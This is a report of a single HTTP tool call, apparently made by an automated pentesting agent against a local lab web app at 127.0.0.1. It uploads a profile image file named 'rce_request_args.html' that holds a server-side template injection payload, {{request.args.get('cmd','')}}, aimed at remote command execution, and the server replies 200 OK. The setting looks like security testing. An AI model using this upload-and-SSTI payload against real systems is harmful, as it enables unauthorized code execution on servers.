# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-7
- **Identifier**: upload_request_args_ssti_templ
- **Call ID**: 3ELBW4AU0TCMeod22kDakh8Il5U

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: "------WebKitFormBoundarySSTI\r\nContent-Disposition: form-data; name=\"name\"\r\n\r\nJohn\r\n------WebKitFormBoundarySSTI\r\nContent-Disposition: form-data; name=\"lastname\"\r\n\r\nDoe\r\n------WebKitFormBoundarySSTI\r\nContent-Disposition: form-data; name=\"email\"\r\n\r\njohn@example.com\r\n------WebKitFormBoundarySSTI\r\nContent-Disposition: form-data; name=\"loan_amount\"\r\n\r\n10000.0\r\n------WebKitFormBoundarySSTI\r\nContent-Disposition: form-data; name=\"loan_term_months\"\r\n\r\n60\r\n------WebKitFormBoundarySSTI\r\nContent-Disposition: form-data; name=\"monthly_payment\"\r\n\r\n212.47\r\n------WebKitFormBoundarySSTI\r\nContent-Disposition: form-data; name=\"image_profile\"; filename=\"rce_request_args.html\"\r\nContent-Type: text/html\r\n\r\n{{request.args.get('cmd','')}}\r\n------WebKitFormBoundarySSTI--"
headers: |-
    Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4
    Content-Type: multipart/form-data; boundary=----WebKitFormBoundarySSTI
https: auto
keyword: "200"
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32788/update_profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32788/update_profile)
[info] request packet (1105 bytes):
POST /update_profile HTTP/1.1
Host: 127.0.0.1:32788
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarySSTI
Content-Length: 756

------WebKitFormBoundarySSTI
Content-Disposition: form-data; name="name"

John
------WebKitFormBoundarySSTI
Content-Disposition: form-data; name="lastname"

Doe
------WebKitFormBoundarySSTI
Content-Disposition: form-data; name="email"

john@example.com
------WebKitFormBoundarySSTI
Content-Disposition: form-data; name="loan_amount"

10000.0
------WebKitFormBoundarySSTI
Content-Disposition: form-data; name="loan_term_months"

60
------WebKitFormBoundarySSTI
Content-Disposition: form-data; name="monthly_payment"

212.47
------WebKitFormBoundarySSTI
Content-Disposition: form-data; name="image_profile"; filename="rce_request_args.html"
Content-Type: text/html

{{request.args.get('cmd','')}}
------WebKitFormBoundarySSTI--

[info] remote 127.0.0.1:32788 is open
[info] dns: 251ns, connect: 214.723µs, server: 15.848538ms, total: 16.964498ms
[info] response: HTTP/1.1 200 OK (body size: 5258)
[info] request packet [size:1105] saved to /home/djx/yakit-projects/temp/http-request-1612779155.txt
[info] response packet [size:5502] saved to /home/djx/yakit-projects/temp/http-response-825268987.txt
[info] response packet too large (5502 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: 200
[info] keyword match:
   1 > HTTP/1.1 200 OK
                 ^~~~  
   2 | Date: Thu, 28 May 2026 05:59:57 GMT
   3 | Server: Apache/2.4.67 (Debian)
   4 | Cache-Control: public, max-age=0

``````````

## STDERR

(empty)
